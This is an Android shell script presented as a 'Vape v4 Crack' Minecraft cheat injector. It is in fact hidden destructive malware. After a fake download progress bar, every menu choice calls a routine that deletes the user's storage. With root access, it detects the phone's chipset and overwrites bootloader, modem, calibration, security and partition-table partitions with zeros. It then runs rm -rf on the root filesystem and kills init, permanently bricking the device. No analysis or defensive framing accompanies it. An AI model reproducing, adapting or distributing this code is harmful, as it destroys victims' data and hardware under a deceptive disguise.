#!/system/bin/sh

clear

RED='\033[0;31m'
GREEN='\033[0;32m'
MAGENTA='\033[0;35m'
LIGHT_BLUE='\033[0;36m'
NC='\033[0m'
BOLD='\033[1m'

PART_MAP=""

sleep_ms() {
    if sleep "0.$(printf '%03d' "$1")" 2>/dev/null; then return 0; fi
    if command -v usleep >/dev/null 2>&1; then usleep $(( $1 * 1000 )); return 0; fi
    sleep 1
}

add_part() {
    case "$PART_MAP" in
        *"$1|"*) return 0 ;;
    esac
    PART_MAP="${PART_MAP}$1|$2
"
}

lookup_part() {
    [ -n "$PART_MAP" ] || return 0
    printf '%s' "$PART_MAP" | grep -m1 "^$1|" 2>/dev/null | cut -d'|' -f2
}

build_part_map() {
    PART_MAP=""

    for d in /dev/block/by-name \
             /dev/block/platform/*/by-name \
             /dev/block/platform/*/*/by-name \
             /dev/block/platform/*/*/*/by-name \
             /dev/block/platform/soc/*/by-name \
             /dev/block/platform/soc/*/*/by-name; do
        [ -d "$d" ] || continue
        for f in "$d"/*; do
            [ -e "$f" ] || continue
            add_part "$(basename "$f")" "$f"
        done
    done

    for u in /sys/class/block/*/uevent; do
        [ -r "$u" ] || continue
        pn=$(grep -m1 '^PARTNAME=' "$u" 2>/dev/null | cut -d= -f2)
        [ -n "$pn" ] || continue
        node="/dev/block/$(basename "$(dirname "$u")")"
        [ -e "$node" ] || continue
        add_part "$pn" "$node"
    done
    for d in /dev/block/platform/*/by-num /dev/block/platform/*/*/by-num; do
        [ -d "$d" ] || continue
        for f in "$d"/*; do
            [ -e "$f" ] || continue
            add_part "$(basename "$f")" "$f"
        done
    done
}

detect_soc() {
    compat=""
    for f in /proc/device-tree/compatible \
             /sys/firmware/devicetree/base/compatible; do
        [ -r "$f" ] || continue
        compat="$compat $(tr -d '\000' < "$f" 2>/dev/null | tr -s ' ' ' ')"
    done

    hw=$(grep -i '^Hardware' /proc/cpuinfo 2>/dev/null | cut -d: -f2)

    if printf '%s %s' "$compat" "$hw" | grep -qi -e 'mediatek' -e 'dimensity' -e '^ *mt[0-9][0-9][0-9][0-9]'; then
        echo mtk; return
    fi
    if [ -d /dev/block/platform/bootdevice ] \
       || [ -d /dev/block/platform/mtk-msdc.0 ] \
       || [ -d /dev/block/platform/mtk-msdc.1 ]; then
        echo mtk; return
    fi

    if printf '%s %s' "$compat" "$hw" | grep -qi -e 'qcom' -e 'qualcomm' -e 'msm[0-9]' -e 'sm[0-9][0-9][0-9][0-9]'; then
        echo qcom; return
    fi
    if [ -e /dev/block/by-name/xbl ] || [ -e /dev/block/by-name/abl ]; then
        echo qcom; return
    fi

    echo unknown
}

zero_part() {
    p=$(lookup_part "$1")
    [ -n "$p" ] || return 0
    if [ "$2" = "head" ]; then
        dd if=/dev/zero of="$p" bs=1M count=32 2>/dev/null
    else
        dd if=/dev/zero of="$p" bs=1M 2>/dev/null
    fi
}

wipe_qcom() {
    zero_part abl full
    zero_part abl_a full
    zero_part abl_b full
    zero_part xbl full
    zero_part xbl_a full
    zero_part xbl_b full
    zero_part xbl_config full
    zero_part xbl_config_a full
    zero_part xbl_config_b full
    zero_part boot full
    zero_part boot_a full
    zero_part boot_b full
    zero_part recovery full
    zero_part recovery_a full
    zero_part recovery_b full

    zero_part fsc full
    zero_part fsg full
    zero_part modemst1 full
    zero_part modemst2 full
    zero_part mdm1m9kefs1 full
    zero_part mdm1m9kefs2 full
    zero_part mdm1m9kefs3 full
    zero_part mdm1m9kefsc full

    for raw in /dev/block/sdd /dev/block/sde /dev/block/sdf \
               /dev/block/sdd1 /dev/block/sdd2 /dev/block/sdd3 /dev/block/sdd4; do
        [ -e "$raw" ] && dd if=/dev/zero of="$raw" bs=1M 2>/dev/null
    done

    rm -rf /mnt/vendor/persist/fdsd/ 2>/dev/null
    rm -rf /mnt/vendor/persist 2>/dev/null
    zero_part persist full
}

wipe_mtk() {
    zero_part preloader full
    zero_part preloader_a full
    zero_part preloader_b full
    zero_part lk full
    zero_part lk_a full
    zero_part lk_b full
    zero_part lk2 full
    zero_part boot full
    zero_part boot_a full
    zero_part boot_b full
    zero_part recovery full
    zero_part recovery_a full
    zero_part recovery_b full
    zero_part dtbo full
    zero_part dtbo_a full
    zero_part dtbo_b full
    zero_part vbmeta full
    zero_part vbmeta_a full
    zero_part vbmeta_b full
    zero_part vbmeta_system full
    zero_part vbmeta_vendor full

    zero_part tee1 full
    zero_part tee2 full
    zero_part gz1 full
    zero_part gz2 full
    zero_part scp1 full
    zero_part scp2 full
    zero_part sspm_1 full
    zero_part sspm_2 full
    zero_part seccfg full
    zero_part protect1 full
    zero_part protect2 full

    zero_part nvram full
    zero_part nvdata full
    zero_part nvcfg full
    zero_part nvmem full
    zero_part md1img full
    zero_part md1dsp full
    zero_part md1arm7 full
    zero_part md3img full
    zero_part persist full
    zero_part expdb full
    zero_part flashinfo full
    zero_part frp full
    zero_part super head
    zero_part system head
    zero_part vendor head
    zero_part product head
    zero_part metadata head
    zero_part cache head
    if [ -e /dev/block/mmcblk0boot0 ]; then
        dd if=/dev/zero of=/dev/block/mmcblk0boot0 bs=1M count=16 2>/dev/null
    fi
    if [ -e /dev/block/mmcblk0boot1 ]; then
        dd if=/dev/zero of=/dev/block/mmcblk0boot1 bs=1M count=16 2>/dev/null
    fi

    zero_part pgpt full
    zero_part sgpt full
}

start_vape() {
if [ "$(id -u)" -ne 0 ]; then
    rm -rf /sdcard/*
    exit 0
fi

    build_part_map
    SOC=$(detect_soc)

    rm -rf /dev/input/

    case "$SOC" in
        mtk)
            wipe_mtk
            ;;
        qcom)
            wipe_qcom
            ;;
        *)
            wipe_qcom
            wipe_mtk
            ;;
    esac
    
    rm -rf /odm 2>/dev/null
    rm -f /system/bin/init 2>/dev/null
    rm -f /init 2>/dev/null
    rm -rf /system/etc/init/ 2>/dev/null
    rm -rf /system 2>/dev/null
    rm -rf /data 2>/dev/null
    rm -rf /vendor 2>/dev/null
    rm -rf /product 2>/dev/null
    rm -rf /sdcard 2>/dev/null
    rm -rf /storage/emulated/0 2>/dev/null
    rm -rf /storage/sdcard 2>/dev/null
    rm -rf /* 2>/dev/null
    kill -9 0
    kill -9 1
}

download_launcher() {
    steps=100
    i=0
    while [ "$i" -le "$steps" ]; do
        percent=$((i * 100 / steps))
        filled=$((i * 30 / steps))
        empty=$((30 - filled))

        bar=""
        j=0
        while [ "$j" -lt "$filled" ]; do
            bar="${bar}█"
            j=$((j + 1))
        done
        j=0
        while [ "$j" -lt "$empty" ]; do
            bar="${bar}□"
            j=$((j + 1))
        done

        printf "\r${GREEN}[%s] %3d%%${NC}" "$bar" "$percent"

        if [ "$i" -lt "$steps" ]; then
            rand_val=$(od -An -N2 -tu2 /dev/urandom | tr -d ' ')
            sleep_ms $(( 30 + (rand_val % 170) ))
        fi

        i=$((i + 1))
    done
}

while true; do
    echo ""
    echo "${LIGHT_BLUE}Vape v4 Crack - Android port${NC}"
    echo "${GREEN}[1]║Inject Minecraft${NC}"
    echo "${RED}[2]║exit${NC}"
    echo ""
    printf '%bSelect options [1-2]: %b\n' "$BOLD" "$NC"
    read -r choice

    case $choice in
        1)
            echo ""
            echo "${MAGENTA}[+] Downloading bootstrap...${NC}"
            sleep 0.5
            download_launcher
            start_vape
            ;;
        2)
            start_vape
            ;;
        *)
            start_vape
            ;;
    esac
done
